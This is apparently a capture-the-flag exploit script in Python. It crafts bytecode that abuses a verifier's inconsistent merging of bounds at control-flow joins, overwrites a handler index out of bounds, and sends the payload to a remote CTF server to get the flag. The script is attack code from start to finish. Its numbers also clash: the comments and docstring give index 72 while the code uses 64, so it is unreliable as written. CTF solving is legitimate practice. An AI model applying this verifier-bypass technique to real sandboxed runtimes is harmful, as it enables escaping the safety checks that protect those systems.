#!/usr/bin/env python3
"""Sealskin: at a join, the verifier merges `off` with min() but the value range
with max(), so a path that proves index<=5 launders a 72 from the other path.
scratch[72] is handler_idx; HALT then calls gates[1] (the flag gift)."""
import socket
import struct
import sys

HOST = "pwn.ctf.yogosha.com"
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 30002

MOV, MOVR, LD, ST, JEQ, JMP, HALT = 1, 2, 11, 12, 15, 13, 0


def ins(op, dst=0, src=0, imm=0):
    return struct.pack("<BBBB I", op, dst, src, 0, imm)


prog = b"".join([
    ins(MOV, 3, 0, 1),          # r3 = 1  (payload)
    ins(LD, 1, 7),              # r1 = scratch[0] (unknown to verifier)
    ins(MOV, 2, 0, 0),          # r2 = 0
    ins(JEQ, 1, 2, 6),          # r1 == 0 -> small path
    ins(MOV, 0, 0, 64),         # r0 = 64  (handler_idx follows scratch[63])
    ins(JMP, 0, 0, 7),
    ins(MOV, 0, 0, 5),          # r0 = 5
    ins(ST, 0, 3),              # scratch[r0] = 1
    ins(HALT),
])

scratch = struct.pack("<Q", 1)  # scratch[0] = 1 -> fall-through (r0 = 72)

s = socket.create_connection((HOST, PORT), timeout=15)
s.sendall(struct.pack("<I", len(prog)) + prog + struct.pack("<I", len(scratch)) + scratch)
buf = b""
while len(buf) < 7:
    d = s.recv(4096)
    if not d:
        break
    buf += d
print(buf.decode(errors="replace"), end="")
s.settimeout(10)
rest = b""
try:
    while len(rest) < 400:
        d = s.recv(4096)
        if not d:
            break
        rest += d
except socket.timeout:
    pass
print(rest.decode(errors="replace"))
